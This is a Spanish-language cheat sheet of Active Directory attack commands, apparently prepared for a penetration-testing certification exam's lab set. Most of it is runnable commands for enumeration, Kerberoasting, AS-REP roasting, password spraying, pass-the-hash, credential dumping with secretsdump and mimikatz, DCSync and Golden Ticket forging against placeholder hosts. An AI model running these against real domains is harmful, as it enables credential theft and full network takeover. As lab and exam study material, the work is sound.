# Comandos — Active Directory

> En el examen el set AD empieza en **assumed breach**: te dan `usuario:contraseña` del dominio. Vale **40 pts** (10+10+20). Objetivo: enumerar → moverse lateral → comprometer el DC.
> ⚠️ **No se puede pivotar con Metasploit**; usa impacket/netexec/evil-winrm/chisel.
> Variables: `$DC` (IP del DC), `$DOMAIN` (`corp.local`), `$USER`, `$PASS`.

## 🧭 Ruta rápida

1. **Preparación:** `/etc/hosts` + **sincroniza la hora** con el DC (Kerberos falla con desfase).
2. **Enumera** con las credenciales dadas: usuarios, grupos, shares, política (`nxc`, `ldapsearch`). (sección 2)
3. **BloodHound** (`bloodhound-python`) → busca rutas a Domain Admins. (sección 3)
4. Ataca Kerberos: **Kerberoasting** (SPN) y **AS-REP** (sin preauth) → crackea. (sección 4)
5. **Reutiliza** credenciales: password spraying, pass-the-hash entre hosts. (secciones 5-6)
6. En un host con **admin local** → `secretsdump` → más hashes/credenciales. (sección 7)
7. Con privilegios de replicación/DA → **DCSync** en el DC → Administrator. (sección 8)
- **Flujo típico:** breach → BloodHound → Kerberoast/AS-REP o spraying → host con admin local → secretsdump → DCSync en el DC.
- **Si te atascas:** revisa en BloodHound delegaciones y ACLs; reutiliza CADA credencial/hash en todos los hosts.

---

## 1. Preparación

```bash
export USER=jdoe PASS='Password1' DOMAIN=corp.local DC=10.10.10.10
echo "$DC  dc01.$DOMAIN $DOMAIN" | sudo tee -a /etc/hosts
# Sincroniza la hora con el DC (imprescindible para Kerberos)
sudo ntpdate $DC 2>/dev/null || sudo rdate -n $DC
```

## 2. Enumeración con credenciales

```bash
# SMB
nxc smb $DC -u $USER -p "$PASS"
nxc smb $DC -u $USER -p "$PASS" --users
nxc smb $DC -u $USER -p "$PASS" --groups
nxc smb $DC -u $USER -p "$PASS" --shares
nxc smb $DC -u $USER -p "$PASS" --pass-pol        # política (¡mira el lockout!)
# LDAP
nxc ldap $DC -u $USER -p "$PASS" --users
ldapsearch -x -H ldap://$DC -D "$USER@$DOMAIN" -w "$PASS" -b "DC=corp,DC=local" > loot/ldap.txt
# enum4linux-ng
enum4linux-ng -A -u $USER -p "$PASS" $DC
# RID brute (si la cuenta es muy limitada)
nxc smb $DC -u $USER -p "$PASS" --rid-brute
```

## 3. BloodHound (mapa del dominio)

```bash
# Recolección remota desde Kali
bloodhound-python -u $USER -p "$PASS" -d $DOMAIN -ns $DC -c All --zip
# o en la víctima: SharpHound.exe -c All  /  Invoke-BloodHound -CollectionMethod All
```
- Carga el `.zip` en BloodHound GUI. Marca tu usuario como *owned* y usa "Shortest paths to Domain Admins", "Kerberoastable", "AS-REP roastable", "ACL abuse", "delegations".

## 4. Ataques Kerberos

### Kerberoasting (cuentas de servicio con SPN)
```bash
impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $DC -request -outputfile kerb.hash
nxc ldap $DC -u $USER -p "$PASS" --kerberoasting kerb.hash
hashcat -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt
```
### AS-REP Roasting (usuarios con "no preauth")
```bash
impacket-GetNPUsers $DOMAIN/ -usersfile loot/users.txt -dc-ip $DC -no-pass -outputfile asrep.hash
impacket-GetNPUsers $DOMAIN/$USER:"$PASS" -request -dc-ip $DC
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
```

**Opciones:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `hashcat -m 13100` | *mode* | Kerberoasting (TGS-REP) |
| `hashcat -m 18200` | *mode* | AS-REP roasting |
| `GetUserSPNs -request` | — | pide los tickets de cuentas con SPN |
| `GetNPUsers -no-pass` | — | usuarios sin preauth (AS-REP) |
| `-dc-ip` | — | IP del controlador de dominio |

## 5. Password spraying (reutilización)

```bash
nxc smb $DC -u loot/users.txt -p 'Season2026!' --continue-on-success
```
> ⚠️ Mira `--pass-pol` antes: una sola contraseña por ronda para no bloquear cuentas.

## 6. Pass-the-Hash / Pass-the-Ticket

```bash
nxc smb <host> -u $USER -H <nthash>
impacket-psexec $DOMAIN/$USER@<host> -hashes :<nthash>
evil-winrm -i <host> -u $USER -H <nthash>
# Ticket Kerberos
export KRB5CCNAME=ticket.ccache
impacket-psexec -k -no-pass $DOMAIN/$USER@dc01.$DOMAIN
```

## 7. Shell y volcado en un host del dominio

```bash
# Shell (elige según puertos/privilegios)
impacket-psexec  $DOMAIN/$USER:"$PASS"@<host>
impacket-wmiexec $DOMAIN/$USER:"$PASS"@<host>     # más sigiloso
evil-winrm -i <host> -u $USER -p "$PASS"
# Volcado de credenciales locales (si admin local)
nxc smb <host> -u $USER -p "$PASS" --sam --lsa
impacket-secretsdump $DOMAIN/$USER:"$PASS"@<host>
# en la víctima: mimikatz → sekurlsa::logonpasswords
```

## 8. Comprometer el dominio

### DCSync (con privilegios de replicación / DA)
```bash
impacket-secretsdump $DOMAIN/$USER:"$PASS"@$DC
impacket-secretsdump $DOMAIN/$USER@$DC -hashes :<nthash>
# mimikatz: lsadump::dcsync /domain:corp.local /user:Administrator
```
Con el hash de Administrator → pass-the-hash al DC → shell SYSTEM → `proof.txt`.

### Golden Ticket (si obtienes el hash de krbtgt)
```bash
impacket-ticketer -nthash <krbtgt_hash> -domain-sid <SID> -domain $DOMAIN Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass $DOMAIN/Administrator@dc01.$DOMAIN
```

## 9. Otros vectores (revisar en BloodHound)

- **Delegación** unconstrained / constrained / RBCD.
- **ACL abuse** (GenericAll/GenericWrite sobre usuario/grupo → resetear contraseña, añadirte a grupo).
- **GPP cpassword** en SYSVOL → `gpp-decrypt`.
- **Credenciales en shares** (SYSVOL/NETLOGON, scripts, descripciones de usuario).

## Qué llevarte

- [ ] `proof.txt` + IP de **cada** host del set comprometido.
- [ ] Flujo documentado (credenciales, técnica, lateral, DC) para el informe.
- [ ] Todo hash/credencial probado en todos los hosts.
